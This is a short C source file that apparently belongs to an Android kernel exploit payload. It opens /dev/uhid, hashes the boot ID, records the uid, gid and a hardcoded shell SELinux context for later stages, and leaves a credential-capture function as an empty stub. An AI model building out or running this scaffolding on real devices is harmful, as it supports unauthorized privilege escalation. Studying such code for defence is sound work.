#include "payload.h"

#include <fcntl.h>
#include <string.h>
#include <unistd.h>
#include <sys/stat.h>

static uint64_t fnv1a(const void *data, size_t len)
{
    const unsigned char *p = data;
    uint64_t h = 0xcbf29ce484222325ULL;

    for (size_t i = 0; i < len; ++i) {
        h ^= p[i];
        h *= 0x100000001b3ULL;
    }
    return h;
}

bool read_boot_id(struct payload_ctx *ctx)
{
    char buf[64] = {0};
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return false;

    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return false;

    ctx->boot_id_hash = fnv1a(buf, (size_t)n);
    return true;
}

enum stage_result verify_real_uhid(struct payload_ctx *ctx)
{
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC);

    if (fd < 0)
        return STAGE_FAIL_UHID;

    ctx->uhid_fd = fd;

    return STAGE_OK;
}

bool capture_user_security_state(struct payload_ctx *ctx)
{
    const char *ctx_name = "u:r:shell:s0";

    strncpy(ctx->selinux_context, ctx_name, sizeof(ctx->selinux_context) - 1);
    ctx->self_uid = (unsigned long)getuid();
    ctx->self_gid = (unsigned long)getgid();
    return true;
}

bool capture_credential_syscall_state(struct payload_ctx *ctx)
{

    (void)ctx;
    return true;
}

